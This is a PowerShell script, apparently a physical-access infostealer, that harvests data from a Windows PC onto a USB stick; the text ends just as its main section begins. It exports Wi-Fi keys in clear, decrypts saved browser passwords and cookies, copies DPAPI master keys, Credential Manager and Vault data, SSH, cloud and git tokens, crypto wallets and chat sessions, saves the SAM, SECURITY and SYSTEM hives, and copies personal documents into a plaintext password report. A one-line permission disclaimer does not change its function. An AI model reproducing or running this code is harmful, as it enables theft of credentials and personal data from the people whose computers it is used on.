<#
=====================================================================
 USB Credential Collector
 Collects saved passwords, accounts and personal data from the
 Windows PC it is run on, and stores everything on the USB stick.

 Use it only on computers you own or have permission to test.
=====================================================================
#>
[CmdletBinding()]
param(
    [string]$OutRoot,
    [switch]$Silent,
    [switch]$SkipDocuments,
    [int]$MaxFileMB = 200,
    [int]$MaxTotalMB = 300,
    [switch]$IncludeSoftwareHive,
    [switch]$Zip
)

$ErrorActionPreference = 'Continue'
$ProgressPreference    = 'SilentlyContinue'

$ScriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path
$StickRoot = if ($env:COLECTOR_OUT) { $env:COLECTOR_OUT } else { Split-Path -Parent $ScriptDir }
if (-not $OutRoot) { $OutRoot = Join-Path $StickRoot 'Collected' }

$Stamp   = Get-Date -Format 'yyyyMMdd-HHmmss'
$Session = "{0}_{1}_{2}" -f $env:COMPUTERNAME, $env:USERNAME, $Stamp

# Collect into a fast local staging folder, then copy the finished result
# to the USB stick in one go (much faster than writing small files to USB).
$Stage = Join-Path $env:TEMP "CollectorUSB\$Session"
$Dest  = Join-Path $OutRoot $Session
$script:LogFile = Join-Path $Stage 'log.txt'
$script:Secrets = New-Object System.Collections.ArrayList
$script:Notes   = New-Object System.Collections.ArrayList
$script:Stat    = @{ Files = 0; Errors = 0 }

foreach ($sub in @('system','wifi','browsers','credentials','keys-tokens','documents','registry')) {
    New-Item -ItemType Directory -Path (Join-Path $Stage $sub) -Force | Out-Null
}

function Log {
    param([string]$Message)
    $line = "{0} {1}" -f (Get-Date -Format 'HH:mm:ss'), $Message
    try {
        $dir = Split-Path -Parent $script:LogFile
        if ($dir -and -not (Test-Path -LiteralPath $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
        Add-Content -LiteralPath $script:LogFile -Value $line -Encoding UTF8
    } catch { }
    if (-not $Silent) { Write-Host $line }
}
function Note {
    param([string]$Message)
    [void]$script:Notes.Add($Message)
    Log "NOTE: $Message"
}
function Add-Secret {
    param([string]$Category, [string]$Source, [string]$Target, [string]$User, [string]$Password)
    [void]$script:Secrets.Add([pscustomobject]@{
        Category = $Category; Source = $Source; Target = $Target
        User = $User; Password = $Password
    })
}

# --------------------------------------------------------------- copying
function Copy-Safe {
    param([string]$Source, [string]$TargetFile)
    try {
        if (-not (Test-Path -LiteralPath $Source)) { return $false }
        $dir = Split-Path -Parent $TargetFile
        if (-not (Test-Path -LiteralPath $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
        $in = [System.IO.File]::Open($Source, 'Open', 'Read', 'ReadWrite,Delete')
        try {
            $out = [System.IO.File]::Create($TargetFile)
            try { $in.CopyTo($out) } finally { $out.Close() }
            $script:Stat.Files++
        } finally { $in.Close() }
        return $true
    }
    catch {
        # second attempt: robocopy in backup mode (can read some locked files)
        try {
            $tmp = [System.IO.Path]::GetTempFileName()
            $null = & robocopy.exe (Split-Path -Parent $Source) $tmp (Split-Path -Leaf $Source) /B /R:0 /W:0 /NJH /NJS /NFL /NDL /NP 2>&1
            $produced = Join-Path $tmp (Split-Path -Leaf $Source)
            if (Test-Path -LiteralPath $produced) {
                if (-not (Test-Path -LiteralPath (Split-Path -Parent $TargetFile))) {
                    New-Item -ItemType Directory -Path (Split-Path -Parent $TargetFile) -Force | Out-Null
                }
                Move-Item -LiteralPath $produced -Destination $TargetFile -Force
                $script:Stat.Files++
                Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue
                return $true
            }
            Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue
        } catch { }
        $script:Stat.Errors++
        Log ("  [!] could not copy {0} (locked or not accessible)" -f $Source)
        return $false
    }
}
function Copy-Tree {
    param([string]$SourceDir, [string]$TargetDir, [string[]]$Exclude = @())
    if (-not (Test-Path -LiteralPath $SourceDir)) { return }
    foreach ($item in Get-ChildItem -LiteralPath $SourceDir -Force -ErrorAction SilentlyContinue) {
        $skip = $false
        foreach ($ex in $Exclude) { if ($item.Name -like $ex) { $skip = $true; break } }
        if ($skip) { continue }
        $target = Join-Path $TargetDir $item.Name
        if ($item.PSIsContainer) { Copy-Tree -SourceDir $item.FullName -TargetDir $target -Exclude $Exclude }
        else { [void](Copy-Safe -Source $item.FullName -TargetFile $target) }
    }
}

# =====================================================================
# 1. SYSTEM INFORMATION
# =====================================================================
function Collect-System {
    Log "== 1/9 system information"
    $d = Join-Path $Stage 'system'
    try {
        $os   = Get-CimInstance Win32_OperatingSystem
        $cs   = Get-CimInstance Win32_ComputerSystem
        $bios = Get-CimInstance Win32_BIOS
        $cpu  = Get-CimInstance Win32_Processor | Select-Object -First 1
        $isAdmin = (New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
        $info = [ordered]@{
            Computer      = $cs.Name
            User          = "$env:USERDOMAIN\$env:USERNAME"
            OS            = $os.Caption
            Version       = $os.Version
            Build         = $os.BuildNumber
            InstalledOn   = $os.InstallDate
            BootedAt      = $os.LastBootUpTime
            Manufacturer  = $cs.Manufacturer
            Model         = $cs.Model
            BIOSSerial    = $bios.SerialNumber
            CPU           = $cpu.Name
            RAM_GB        = [math]::Round($cs.TotalPhysicalMemory / 1GB, 1)
            IsAdmin       = $isAdmin
            TimeZone      = (Get-TimeZone).DisplayName
            Culture       = (Get-Culture).Name
        }
        ($info.GetEnumerator() | ForEach-Object { "{0,-14}: {1}" -f $_.Key, $_.Value }) -join "`r`n" |
            Set-Content -LiteralPath (Join-Path $d 'system.txt') -Encoding UTF8
        Log ("  PC: {0} | user: {1} | admin: {2}" -f $cs.Name, $env:USERNAME, $isAdmin)
    } catch { Log "  [!] system info: $($_.Exception.Message)" }

    $commands = @{
        'local-users.txt'   = 'net user'
        'administrators.txt'= 'net localgroup administrators'
        'sessions.txt'      = 'query user'
        'processes.txt'     = 'tasklist /v'
        'net-ipconfig.txt'  = 'ipconfig /all'
        'net-arp.txt'       = 'arp -a'
        'net-connections.txt' = 'netstat -ano'
        'net-shares.txt'    = 'net use'
        'net-dns-cache.txt' = 'ipconfig /displaydns'
        'groups.txt'        = 'net localgroup'
        'hotfixes.txt'      = 'wmic qfe list brief'
        'environment.txt'   = 'set'
    }
    foreach ($k in $commands.Keys) {
        try { & cmd.exe /c "$($commands[$k]) 2>&1" | Out-File -FilePath (Join-Path $d $k) -Encoding UTF8 } catch { }
    }
    try { whoami /all 2>&1 | Out-File (Join-Path $d 'whoami-all.txt') -Encoding UTF8 } catch { }

    try {
        $keys = @(
            'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*',
            'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*',
            'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*'
        )
        Get-ItemProperty $keys -ErrorAction SilentlyContinue | Where-Object { $_.DisplayName } |
            Select-Object DisplayName, DisplayVersion, Publisher, InstallDate | Sort-Object DisplayName -Unique |
            Format-Table -AutoSize | Out-String -Width 300 |
            Set-Content -LiteralPath (Join-Path $d 'installed-software.txt') -Encoding UTF8
    } catch { }

    try { [void](Copy-Safe "$env:SystemRoot\System32\drivers\etc\hosts" (Join-Path $d 'hosts.txt')) } catch { }
    Log "  done"
}

# =====================================================================
# 2. WI-FI (SSID + password)
# =====================================================================
function Collect-Wifi {
    Log "== 2/9 Wi-Fi networks and their passwords"
    $d = Join-Path $Stage 'wifi'
    $xmlDir = Join-Path $d 'profiles-xml'
    New-Item -ItemType Directory -Path $xmlDir -Force | Out-Null
    try {
        & cmd.exe /c "`"netsh`" wlan export profile folder=`"$xmlDir`" key=clear >nul 2>&1"
        $found = New-Object System.Collections.ArrayList
        Get-ChildItem -LiteralPath $xmlDir -Filter *.xml -ErrorAction SilentlyContinue | ForEach-Object {
            try {
                [xml]$x = Get-Content -LiteralPath $_.FullName -Encoding UTF8
                $ssid = $x.WLANProfile.name
                $key  = $x.WLANProfile.MSM.security.sharedKey.keyMaterial
                $auth = $x.WLANProfile.MSM.security.authEncryption.authentication
                [void]$found.Add([pscustomobject]@{ SSID = $ssid; Password = $key; Authentication = $auth })
                Add-Secret 'Wi-Fi' 'Windows' $ssid '(network)' $key
            } catch { }
        }
        if ($found.Count -gt 0) {
            $found | Format-Table -AutoSize | Out-String -Width 200 |
                Set-Content -LiteralPath (Join-Path $d 'wifi-passwords.txt') -Encoding UTF8
            Log ("  {0} Wi-Fi networks, {1} with a password" -f $found.Count, (@($found | Where-Object { $_.Password }).Count))
        } else { Log "  no saved Wi-Fi networks" }
    } catch { Log "  [!] wifi: $($_.Exception.Message)" }
}

# =====================================================================
# 3. BROWSERS (Chromium family + Firefox / Thunderbird)
# =====================================================================
function Get-ChromiumKeys {
    param([string]$LocalStatePath)
    $result = @{ V10 = $null; V20 = $null; Notes = @() }
    if (-not (Test-Path -LiteralPath $LocalStatePath)) { $result.Notes += 'Local State missing'; return $result }
    try {
        $json = Get-Content -LiteralPath $LocalStatePath -Raw -Encoding UTF8
        try { $result.V10 = [Colector.Chrome]::KeyFromLocalState($json) } catch { $result.Notes += "v10 key: $($_.Exception.Message)" }
        $m = [regex]::Match($json, '"app_bound_encrypted_key"\s*:\s*"([^"]+)"')
        if ($m.Success) {
            $info = ''
            try { $result.V20 = [Colector.AppBound]::GetKey($m.Groups[1].Value, [ref]$info) } catch { $info = $_.Exception.Message }
            if ($result.V20) { $result.Notes += "v20 key: OK ($info)" }
            else { $result.Notes += "v20 key: not available ($info)" }
        }
    } catch { $result.Notes += $_.Exception.Message }
    return $result
}

function Collect-ChromiumProfile {
    param([string]$Browser, [string]$ProfileDir, [string]$LocalStatePath, [string]$DestBrowser, [string]$ProfileName)

    $dst = Join-Path $DestBrowser $ProfileName
    New-Item -ItemType Directory -Path $dst -Force | Out-Null

    $files = @('Login Data', 'Login Data For Account', 'Cookies', 'Network\Cookies', 'History',
               'Bookmarks', 'Web Data', 'Preferences', 'Top Sites', 'Shortcuts',
               'Affiliation Database', 'Extension Cookies')
    foreach ($f in $files) {
        $src = Join-Path $ProfileDir $f
        if (Test-Path -LiteralPath $src) {
            [void](Copy-Safe -Source $src -TargetFile (Join-Path $dst ($f -replace '\\', '_')))
        }
    }
    if ($LocalStatePath -and (Test-Path -LiteralPath $LocalStatePath)) {
        [void](Copy-Safe -Source $LocalStatePath -TargetFile (Join-Path $dst 'Local State'))
    }

    $keys = Get-ChromiumKeys -LocalStatePath $LocalStatePath
    foreach ($n in $keys.Notes) { Log ("    {0}: {1}" -f $ProfileName, $n) }

    # ---- saved passwords
    $loginCopy = Join-Path $dst 'Login Data'
    if (Test-Path -LiteralPath $loginCopy) {
        $rows = $null
        try { $rows = [Colector.Sq]::Query($loginCopy, "select origin_url, action_url, username_value, password_value, datetime(date_created/1000000-11644473600,'unixepoch') from logins") }
        catch { Log "    [!] reading Login Data: $($_.Exception.Message)" }
        if ($rows) {
            foreach ($r in $rows) {
                $blob = $null
                try { $blob = [Colector.Util]::HexToBytes($r[3]) } catch { }
                $password = ''
                if ($blob -and $blob.Length -gt 0) {
                    $prefix = ''
                    if ($blob.Length -ge 3) { $prefix = [Text.Encoding]::ASCII.GetString($blob, 0, 3) }
                    $keyToUse = if ($prefix -eq 'v20') { $keys.V20 } else { $keys.V10 }
                    try { $password = [Colector.Chrome]::Decrypt($keyToUse, $blob) }
                    catch {
                        $password = ''
                        if ($prefix -eq 'v20' -and $keyToUse) {
                            Note "$Browser/$ProfileName : v20 password could not be decrypted ($($_.Exception.Message))"
                        }
                    }
                    if ($null -eq $password) { $password = '' }
                    if ($password -eq '' -and $prefix -eq 'v20' -and -not $keys.V20) {
                        $password = '(v20 - administrator rights required)'
                    }
                }
                if ($r[1]) { Add-Secret $Browser "$Browser/$ProfileName" $r[0] $r[2] $password }
            }
        }
    }

    # ---- cookies (active sessions)
    foreach ($cookieFile in @('Network_Cookies', 'Cookies')) {
        $cc = Join-Path $dst $cookieFile
        if (-not (Test-Path -LiteralPath $cc)) { continue }
        $rows = $null
        try { $rows = [Colector.Sq]::Query($cc, "select host_key, name, path, is_secure, value, encrypted_value from cookies") } catch { }
        if (-not $rows) { continue }
        $lines = New-Object System.Collections.ArrayList
        foreach ($r in $rows) {
            $value = $r[4]
            if (-not $value) {
                $blob = $null
                try { $blob = [Colector.Util]::HexToBytes($r[5]) } catch { }
                if ($blob -and $blob.Length -gt 0) {
                    $prefix = ''
                    if ($blob.Length -ge 3) { $prefix = [Text.Encoding]::ASCII.GetString($blob, 0, 3) }
                    $keyToUse = if ($prefix -eq 'v20') { $keys.V20 } else { $keys.V10 }
                    try {
                        $text = [Colector.Chrome]::Decrypt($keyToUse, $blob)
                        if ($text -and $prefix -ne '' -and $text.Length -ge 32) { $value = $text.Substring(32) } else { $value = $text }
                    } catch { $value = '' }
                }
            }
            if ($value) { [void]$lines.Add(("{0}`t{1}`t{2}`t{3}`t{4}" -f $r[0], $r[1], $r[2], $r[3], $value)) }
        }
        if ($lines.Count -gt 0) {
            Set-Content -LiteralPath (Join-Path $dst ("cookies_" + $cookieFile + '.txt')) -Value $lines -Encoding UTF8
        }
    }
}

function Collect-Browsers {
    Log "== 3/9 browsers and saved passwords"

    $local = $env:LOCALAPPDATA
    $roam  = $env:APPDATA
    $candidates = @(
        @{ N = 'Chrome';      P = "$local\Google\Chrome\User Data" },
        @{ N = 'Chrome Beta'; P = "$local\Google\Chrome Beta\User Data" },
        @{ N = 'Edge';        P = "$local\Microsoft\Edge\User Data" },
        @{ N = 'Edge Beta';   P = "$local\Microsoft\Edge Beta\User Data" },
        @{ N = 'Brave';       P = "$local\BraveSoftware\Brave-Browser\User Data" },
        @{ N = 'Vivaldi';     P = "$local\Vivaldi\User Data" },
        @{ N = 'Chromium';    P = "$local\Chromium\User Data" },
        @{ N = 'Yandex';      P = "$local\Yandex\YandexBrowser\User Data" },
        @{ N = 'Opera';       P = "$roam\Opera Software\Opera Stable" },
        @{ N = 'Opera GX';    P = "$roam\Opera Software\Opera GX Stable" }
    )

    $profiles = New-Object System.Collections.ArrayList
    foreach ($c in $candidates) {
        if (-not (Test-Path -LiteralPath $c.P)) { continue }
        $ls = Join-Path $c.P 'Local State'
        $subs = Get-ChildItem -LiteralPath $c.P -Directory -ErrorAction SilentlyContinue | Where-Object {
            (Test-Path -LiteralPath (Join-Path $_.FullName 'Login Data')) -or
            (Test-Path -LiteralPath (Join-Path $_.FullName 'Network\Cookies')) -or
            (Test-Path -LiteralPath (Join-Path $_.FullName 'History'))
        }
        if ($subs) {
            foreach ($s in $subs) { [void]$profiles.Add(@{ N = $c.N; D = $s.FullName; L = $ls; P = $s.Name }) }
        } elseif (Test-Path -LiteralPath (Join-Path $c.P 'Login Data')) {
            [void]$profiles.Add(@{ N = $c.N; D = $c.P; L = $ls; P = 'Default' })
        }
    }

    # automatic scan: Electron / WebView2 apps that store credentials too
    try {
        $covered = @()
        foreach ($c in $candidates) { $covered += $c.P }
        $extra = Get-ChildItem -Path $local -Recurse -Depth 5 -Filter 'Login Data' -File -ErrorAction SilentlyContinue | Select-Object -First 80
        foreach ($e in $extra) {
            $pd = Split-Path -Parent $e.FullName
            if ($pd -match '\\Temp\\') { continue }
            $already = $false
            foreach ($p in $profiles) { if ($p.D -eq $pd) { $already = $true; break } }
            foreach ($a in $covered) { if ($pd.StartsWith($a, [StringComparison]::OrdinalIgnoreCase)) { $already = $true; break } }
            if ($already) { continue }
            $parent = Split-Path -Parent $pd
            $app = Split-Path -Leaf $parent
            if ($app -match '^(EBWebView|User Data)$') { $app = Split-Path -Leaf (Split-Path -Parent $parent) }
            $ls = Join-Path $parent 'Local State'
            if (-not (Test-Path -LiteralPath $ls)) { $ls = Join-Path (Split-Path -Parent $parent) 'Local State' }
            $profName = ($app + '_' + (Split-Path -Leaf $pd)) -replace '[^\w\.\-]', '_'
            [void]$profiles.Add(@{ N = 'Apps'; D = $pd; L = $ls; P = $profName })
        }
    } catch { Log "  [!] app scan: $($_.Exception.Message)" }

    foreach ($p in $profiles) {
        try {
            Collect-ChromiumProfile -Browser $p.N -ProfileDir $p.D -LocalStatePath $p.L `
                -DestBrowser (Join-Path (Join-Path $Stage 'browsers') $p.N) -ProfileName $p.P
            Log ("  {0} / {1}" -f $p.N, $p.P)
        } catch { Log "  [!] $($p.N)/$($p.P): $($_.Exception.Message)" }
    }

    # ---- Firefox and Thunderbird
    foreach ($ff in @(
        @{ N = 'Firefox';     P = "$roam\Mozilla\Firefox\Profiles" },
        @{ N = 'Thunderbird'; P = "$roam\Thunderbird\Profiles" })) {
        if (-not (Test-Path -LiteralPath $ff.P)) { continue }
        foreach ($prof in Get-ChildItem -LiteralPath $ff.P -Directory -ErrorAction SilentlyContinue) {
            $dst = Join-Path (Join-Path (Join-Path $Stage 'browsers') $ff.N) $prof.Name
            New-Item -ItemType Directory -Path $dst -Force | Out-Null
            foreach ($f in @('logins.json', 'key4.db', 'key3.db', 'cert9.db', 'cookies.sqlite', 'places.sqlite', 'prefs.js', 'formhistory.sqlite')) {
                $src = Join-Path $prof.FullName $f
                if (Test-Path -LiteralPath $src) { [void](Copy-Safe -Source $src -TargetFile (Join-Path $dst $f)) }
            }
            $loginsPath = Join-Path $dst 'logins.json'
            $key4Path   = Join-Path $dst 'key4.db'
            if ((Test-Path -LiteralPath $loginsPath) -and (Test-Path -LiteralPath $key4Path)) {
                try {
                    $key = [Colector.Firefox]::GetKey($key4Path, '')
                    if ($key) {
                        $j = Get-Content -LiteralPath $loginsPath -Raw -Encoding UTF8 | ConvertFrom-Json
                        foreach ($l in $j.logins) {
                            $u = ''; $p = ''
                            try { $u = [Colector.Firefox]::DecryptLogin($l.encryptedUsername, $key) } catch { }
                            try { $p = [Colector.Firefox]::DecryptLogin($l.encryptedPassword, $key) } catch { }
                            Add-Secret $ff.N "$($ff.N)/$($prof.Name)" $l.hostname $u $p
                        }
                        Log ("  {0} / {1}: {2} passwords decrypted" -f $ff.N, $prof.Name, @($j.logins).Count)
                    } else {
                        Note "$($ff.N)/$($prof.Name): a Primary Password (master password) is set - passwords cannot be decrypted automatically"
                    }
                } catch { Log "  [!] $($ff.N) decryption: $($_.Exception.Message)" }
            }
        }
    }
    Log "  done"
}

# =====================================================================
# 4. CREDENTIAL MANAGER / VAULT / DPAPI
# =====================================================================
function Collect-Credentials {
    Log "== 4/9 Credential Manager, Vault and DPAPI master keys"
    $d = Join-Path $Stage 'credentials'
    try { & cmdkey.exe /list 2>&1 | Out-File (Join-Path $d 'cmdkey-list.txt') -Encoding UTF8 } catch { }
    try { & vaultcmd.exe /listcreds:"Windows Credentials" /all 2>&1 | Out-File (Join-Path $d 'vault-credentials.txt') -Encoding UTF8 } catch { }
    try { & vaultcmd.exe /list 2>&1 | Out-File (Join-Path $d 'vault-list.txt') -Encoding UTF8 } catch { }

    foreach ($c in @(
        @{ S = "$env:APPDATA\Microsoft\Credentials";      D = 'Credentials-Roaming' },
        @{ S = "$env:LOCALAPPDATA\Microsoft\Credentials"; D = 'Credentials-Local' },
        @{ S = "$env:APPDATA\Microsoft\Protect";          D = 'DPAPI-Protect-masterkeys' },
        @{ S = "$env:LOCALAPPDATA\Microsoft\Vault";       D = 'Vault' })) {
        if (Test-Path -LiteralPath $c.S) { Copy-Tree -SourceDir $c.S -TargetDir (Join-Path $d $c.D) }
    }
    if (-not (Test-Path -LiteralPath (Join-Path $d 'DPAPI-Protect-masterkeys'))) {
        Note "DPAPI master keys (AppData\Roaming\Microsoft\Protect) could not be copied - offline decryption of credentials will not be possible"
    }
    try {
        Get-ChildItem Cert:\CurrentUser\My -ErrorAction SilentlyContinue |
            Select-Object Subject, Issuer, Thumbprint, NotAfter, HasPrivateKey |
            Format-Table -AutoSize | Out-String -Width 300 |
            Set-Content -LiteralPath (Join-Path $d 'personal-certificates.txt') -Encoding UTF8
    } catch { }
    Log "  done"
}

# =====================================================================
# 5. KEYS, TOKENS, FTP CLIENTS, OTHER ACCOUNTS
# =====================================================================
function Collect-KeysAndTokens {
    Log "== 5/9 SSH keys, tokens, FTP clients, other accounts"
    $d = Join-Path $Stage 'keys-tokens'
    $homeDir = $env:USERPROFILE
    $items = @(
        '.git-credentials', '.gitconfig', '.netrc', '.npmrc', '.pypirc', '.terraformrc',
        '.ssh', '.aws', '.azure', '.kube', '.docker', '.config\gcloud', '.cargo\credentials.toml',
        '.gnupg', '.msmtprc', '.my.cnf', '.pgpass', '.s3cfg', '.vault-token',
        '.bash_history', '.zsh_history', '.python_history', '.node_repl_history', '.wget-hsts',
        'AppData\Roaming\FileZilla', 'AppData\Roaming\WinSCP.ini', 'AppData\Roaming\GHISLER',
        'AppData\Roaming\Cyberduck', 'AppData\Roaming\SmartFTP', 'AppData\Roaming\Subversion',
        'AppData\Roaming\Electrum\wallets',
        'AppData\Roaming\Code\User\settings.json', 'AppData\Roaming\Code\User\globalStorage\state.vscdb',
        'AppData\Roaming\discord\Local Storage', 'AppData\Roaming\Slack\Local Storage',
        'AppData\Roaming\Microsoft\Teams\Local Storage',
        'AppData\Roaming\Telegram Desktop\tdata', 'AppData\Local\Telegram Desktop\tdata',
        'AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine',
        'AppData\Local\Steam\config', 'AppData\Roaming\Steam\config',
        'AppData\Roaming\OpenVPN', 'AppData\Roaming\qBittorrent'
    )
    foreach ($f in $items) {
        $src = Join-Path $homeDir $f
        if (-not (Test-Path -LiteralPath $src)) { continue }
        $target = Join-Path $d ($f -replace '[\\:]', '_')
        if ((Get-Item -LiteralPath $src).PSIsContainer) {
            Copy-Tree -SourceDir $src -TargetDir $target -Exclude @('*.log','Cache','cache','Code Cache','GPUCache','*.tmp')
        } else {
            [void](Copy-Safe -Source $src -TargetFile $target)
        }
    }

    # FileZilla stores passwords as base64 - decode them into the report
    try {
        foreach ($fz in @('recentservers.xml', 'sitemanager.xml')) {
            $fp = Join-Path (Join-Path $env:APPDATA 'FileZilla') $fz
            if (Test-Path -LiteralPath $fp) {
                try {
                    [xml]$x = Get-Content -LiteralPath $fp -Raw -Encoding UTF8
                    foreach ($srv in $x.SelectNodes('//Server')) {
                        $pw = $srv.Pass
                        if ($pw) { try { $pw = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($pw)) } catch { } }
                        if ($srv.Host -or $srv.User) { Add-Secret 'FileZilla' "FileZilla/$fz" $srv.Host $srv.User $pw }
                    }
                } catch { }
            }
        }
    } catch { }

    try { & reg.exe export "HKCU\Software\SimonTatham\PuTTY" (Join-Path $d 'putty-sessions.reg') /y 2>&1 | Out-Null } catch { }
    Log ("  {0} items copied" -f (Get-ChildItem -LiteralPath $d -Recurse -File -ErrorAction SilentlyContinue).Count)
}

# =====================================================================
# 6. DOCUMENTS AND PERSONAL FILES
# =====================================================================
function Collect-Documents {
    if ($SkipDocuments) { Log "== 6/9 documents: skipped"; return }
    Log "== 6/9 documents, desktop, downloads, pictures"
    $h = $env:USERPROFILE
    $folders = @(
        @{ S = "$h\Desktop";   D = 'Desktop' },
        @{ S = "$h\Documents"; D = 'Documents' },
        @{ S = "$h\Downloads"; D = 'Downloads' },
        @{ S = "$h\Pictures";  D = 'Pictures' },
        @{ S = "$h\Videos";    D = 'Videos' },
        @{ S = "$h\Music";     D = 'Music' },
        @{ S = "$h\Favorites"; D = 'Favorites' },
        @{ S = "$h\Contacts";  D = 'Contacts' },
        @{ S = "$h\OneDrive";  D = 'OneDrive' }
    )
    $maxBytes = [long]$MaxFileMB * 1MB
    $totalBytes = [long]0
    foreach ($f in $folders) {
        if (-not (Test-Path -LiteralPath $f.S)) { continue }
        if ($totalBytes -ge ([long]$MaxTotalMB * 1MB)) { Note "document limit ($MaxTotalMB MB) reached - remaining folders skipped"; break }
        $target = Join-Path (Join-Path $Stage 'documents') $f.D
        if ($f.D -eq 'Documents' -or $f.D -eq 'Desktop' -or $f.D -eq 'Downloads') { }
        New-Item -ItemType Directory -Path $target -Force | Out-Null
        try {
            $rargs = @($f.S, $target, '/E', '/R:0', '/W:0', '/XJ', '/NFL', '/NDL', '/NJH', '/NJS', '/NP',
                       "/MAX:$maxBytes", '/XD', 'node_modules', '.git', '$RECYCLE.BIN', 'AppData')
            $null = & robocopy.exe @rargs 2>&1
            $files = Get-ChildItem -LiteralPath $target -Recurse -File -ErrorAction SilentlyContinue
            $size = ($files | Measure-Object Length -Sum).Sum
            if ($size) { $totalBytes += $size }
            Log ("  {0}: {1} files, {2} MB" -f $f.D, $files.Count, [math]::Round(($size / 1MB), 1))
        } catch { Log "  [!] $($f.D): $($_.Exception.Message)" }
    }
}

# =====================================================================
# 7. REGISTRY HIVES (Windows account passwords)
# =====================================================================
function Collect-Registry {
    Log "== 7/9 registry (SAM/SECURITY/SYSTEM for Windows account passwords)"
    $d = Join-Path $Stage 'registry'
    $hives = @('SAM', 'SECURITY', 'SYSTEM')
    if ($IncludeSoftwareHive) { $hives += 'SOFTWARE' }
    foreach ($hive in $hives) {
        $target = Join-Path $d "$hive.hiv"
        try {
            & reg.exe save "HKLM\$hive" $target /y 2>&1 | Out-Null
            if (Test-Path -LiteralPath $target) { Log "  $hive saved" }
            else { Log "  [!] $hive could not be saved (administrator rights required)" }
        } catch { }
    }
    try { & reg.exe export "HKCU\Software" (Join-Path $d 'HKCU-Software.reg') /y 2>&1 | Out-Null } catch { }
    Log "  done"
}

# =====================================================================
# 8. BROWSING HISTORY
# =====================================================================
function Collect-History {
    Log "== 8/9 browsing history"
    $root = Join-Path $Stage 'browsers'
    $count = 0
    Get-ChildItem -LiteralPath $root -Recurse -Filter 'History' -File -ErrorAction SilentlyContinue | ForEach-Object {
        try {
            $rows = [Colector.Sq]::Query($_.FullName, "select url, title, visit_count, datetime(last_visit_time/1000000-11644473600,'unixepoch') from urls order by last_visit_time desc limit 2000")
            if ($rows -and $rows.Count -gt 0) {
                $rows | ForEach-Object { "{0}`t{1}`t{2}`t{3}" -f $_[0], $_[1], $_[2], $_[3] } |
                    Set-Content -LiteralPath (Join-Path $_.DirectoryName 'history.txt') -Encoding UTF8
                $count++
            }
        } catch { }
    }
    Log "  history extracted from $count profiles"
}

# =====================================================================
# 9. REPORT
# =====================================================================
function Write-Report {
    Log "== 9/9 report"
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine("PASSWORDS AND ACCOUNTS COLLECTED")
    [void]$sb.AppendLine("Computer: $env:COMPUTERNAME   User: $env:USERNAME   Date: $(Get-Date -Format 'yyyy-MM-dd HH:mm')")
    [void]$sb.AppendLine("Total entries: $($script:Secrets.Count)")
    [void]$sb.AppendLine("")
    foreach ($g in ($script:Secrets | Group-Object Category)) {
        [void]$sb.AppendLine("=============== $($g.Name) ($($g.Count)) ===============")
        foreach ($p in $g.Group) {
            [void]$sb.AppendLine(("Source   : {0}`r`nTarget   : {1}`r`nUser     : {2}`r`nPassword : {3}`r`n" -f $p.Source, $p.Target, $p.User, $p.Password))
        }
    }
    Set-Content -LiteralPath (Join-Path $Stage 'PASSWORDS.txt') -Value $sb.ToString() -Encoding UTF8
    $script:Secrets | Export-Csv -LiteralPath (Join-Path $Stage 'PASSWORDS.csv') -NoTypeInformation -Encoding UTF8

    $files = Get-ChildItem -LiteralPath $Stage -Recurse -File -ErrorAction SilentlyContinue
    $totalMB = [math]::Round((($files | Measure-Object Length -Sum).Sum) / 1MB, 1)
    $rep = New-Object System.Text.StringBuilder
    [void]$rep.AppendLine("USB COLLECTION REPORT")
    [void]$rep.AppendLine("=====================")
    [void]$rep.AppendLine("Session    : $Session")
    [void]$rep.AppendLine("Computer   : $env:COMPUTERNAME")
    [void]$rep.AppendLine("User       : $env:USERDOMAIN\$env:USERNAME")
    [void]$rep.AppendLine("Date       : $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
    [void]$rep.AppendLine("Folder     : $Dest")
    [void]$rep.AppendLine("")
    [void]$rep.AppendLine("PASSWORD / ACCOUNT ENTRIES: $($script:Secrets.Count)")
    foreach ($g in ($script:Secrets | Group-Object Category)) { [void]$rep.AppendLine(("  {0,-16} {1}" -f $g.Name, $g.Count)) }
    [void]$rep.AppendLine("")
    [void]$rep.AppendLine("FILES COLLECTED: $($files.Count)   TOTAL: $totalMB MB")
    [void]$rep.AppendLine("")
    if ($script:Notes.Count -gt 0) {
        [void]$rep.AppendLine("NOTES / LIMITATIONS:")
        foreach ($n in $script:Notes) { [void]$rep.AppendLine("  - $n") }
        [void]$rep.AppendLine("")
    }
    [void]$rep.AppendLine("CONTENTS:")
    [void]$rep.AppendLine("  PASSWORDS.txt / PASSWORDS.csv - every password and account found, in clear text")
    [void]$rep.AppendLine("  system\        - machine name, users, BIOS serial, installed software, network config")
    [void]$rep.AppendLine("  wifi\          - SSID + passwords + exported XML profiles")
    [void]$rep.AppendLine("  browsers\      - full browser profiles and databases (Chrome, Edge, Firefox, ...)")
    [void]$rep.AppendLine("  credentials\   - Windows Credential Manager, Vault, DPAPI master keys, certificates")
    [void]$rep.AppendLine("  keys-tokens\   - SSH keys, tokens, FTP clients, wallets, shell history")
    [void]$rep.AppendLine("  documents\     - Desktop, Documents, Downloads, Pictures, Videos, OneDrive")
    [void]$rep.AppendLine("  registry\      - SAM, SECURITY, SYSTEM, SOFTWARE hives (Windows account hashes)")
    [void]$rep.AppendLine("  history.txt    - browsing history per browser profile")
    [void]$rep.AppendLine("")
    [void]$rep.AppendLine("NOTE: data is stored unencrypted on the USB stick. Keep it safe and only use it on")
    [void]$rep.AppendLine("      computers you own or have permission to test.")
    Set-Content -LiteralPath (Join-Path $Stage 'REPORT.txt') -Value $rep.ToString() -Encoding UTF8
}

# =====================================================================
# MAIN
# =====================================================================
$t0 = Get-Date
